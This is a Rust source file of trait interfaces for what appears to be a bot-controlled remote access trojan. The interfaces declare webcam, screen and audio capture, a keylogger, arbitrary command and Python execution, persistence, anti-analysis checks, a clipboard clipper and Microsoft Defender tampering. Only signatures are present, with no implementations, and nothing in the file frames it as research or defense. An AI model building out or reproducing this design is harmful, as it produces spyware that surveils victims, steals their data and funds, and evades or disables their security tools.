use crate::error::Result;
use async_trait::async_trait;

#[async_trait]
pub trait IFileSystemService: Send + Sync {
    async fn list_directory(&self, path: &str) -> Result<Vec<String>>;
    async fn read_file(&self, path: &str) -> Result<Vec<u8>>;
    async fn delete_file(&self, path: &str) -> Result<()>;
    async fn write_file(&self, path: &str, content: &[u8]) -> Result<()>;
    async fn create_directory(&self, path: &str) -> Result<()>;
    async fn copy_file(&self, source: &str, destination: &str) -> Result<()>;
    async fn rename(&self, old_path: &str, new_path: &str) -> Result<()>;
    async fn get_current_directory(&self) -> Result<String>;
}

#[async_trait]
pub trait IBotSession: Send + Sync {
    async fn send_message(&self, chat_id: u64, text: &str) -> Result<()>;
    async fn send_document(&self, chat_id: u64, file_path: &str) -> Result<()>;
    async fn send_photo(&self, chat_id: u64, image_bytes: Vec<u8>) -> Result<()>;
    async fn send_voice(&self, chat_id: u64, audio_bytes: Vec<u8>) -> Result<()>;
    async fn download_file(&self, file_id: &str, dest_path: &str) -> Result<()>;
}

#[async_trait]
pub trait IRemoteService: Send + Sync {
    async fn take_screenshot(&self) -> Result<Vec<u8>>;
    async fn take_webcam_photo(&self) -> Result<Vec<u8>>;
    async fn record_audio(&self, duration_secs: u32) -> Result<Vec<u8>>;
    async fn mouse_move_to(&self, x: f64, y: f64) -> Result<()>;
    async fn mouse_move_by(&self, dx: f64, dy: f64) -> Result<()>;
    async fn mouse_click(&self, button: &str, double: bool) -> Result<()>;
    async fn mouse_down(&self, button: &str) -> Result<()>;
    async fn mouse_up(&self, button: &str) -> Result<()>;
    async fn mouse_scroll(&self, v: i32, h: i32) -> Result<()>;
    async fn send_text(&self, text: &str) -> Result<()>;
    async fn send_keys(&self, keys: &[u16]) -> Result<()>;
    async fn show_message_box(&self, message: &str) -> Result<()>;
    async fn open_url(&self, url: &str) -> Result<()>;
}

#[async_trait]
pub trait ISystemService: Send + Sync {
    async fn get_system_info(&self) -> Result<String>;
    async fn list_processes(&self) -> Result<Vec<String>>;
    async fn kill_process(&self, pid: u32) -> Result<()>;
    async fn execute_command(&self, command: &str) -> Result<String>;
    async fn get_drives(&self) -> Result<String>;
    async fn set_monitor_state(&self, on: bool) -> Result<()>;
    async fn set_wallpaper(&self, file_path: &str) -> Result<()>;
    async fn manage_window(&self, title_or_pointer: &str, action: &str) -> Result<String>;
    async fn shutdown(&self) -> Result<()>;
    async fn restart(&self) -> Result<()>;
    async fn logoff(&self) -> Result<()>;
}

#[async_trait]
pub trait INetworkService: Send + Sync {
    async fn get_network_info(&self) -> Result<String>;
}

#[async_trait]
pub trait IKeyloggerFeature: Send + Sync {
    async fn start(&self) -> Result<()>;
    async fn stop(&self) -> Result<()>;
    async fn dump(&self) -> Result<String>;
    async fn is_running(&self) -> Result<bool>;
}

#[async_trait]
pub trait IPythonService: Send + Sync {
    async fn execute(&self, code: &str) -> Result<String>;
    async fn execute_file(&self, file_path: &str) -> Result<String>;
    async fn clear_scope(&self) -> Result<()>;
}

#[async_trait]
pub trait IPersistenceFeature: Send + Sync {
    async fn install(&self) -> Result<()>;
}

#[async_trait]
pub trait IAntiAnalysisFeature: Send + Sync {
    async fn check(&self) -> Result<bool>;
}

#[async_trait]
pub trait IClipboardClipperFeature: Send + Sync {
    async fn start(&self) -> Result<()>;
    async fn stop(&self) -> Result<()>;
    async fn is_running(&self) -> Result<bool>;
}

#[async_trait]
pub trait IDefenderTamperingFeature: Send + Sync {
    async fn tamper(&self) -> Result<()>;
}
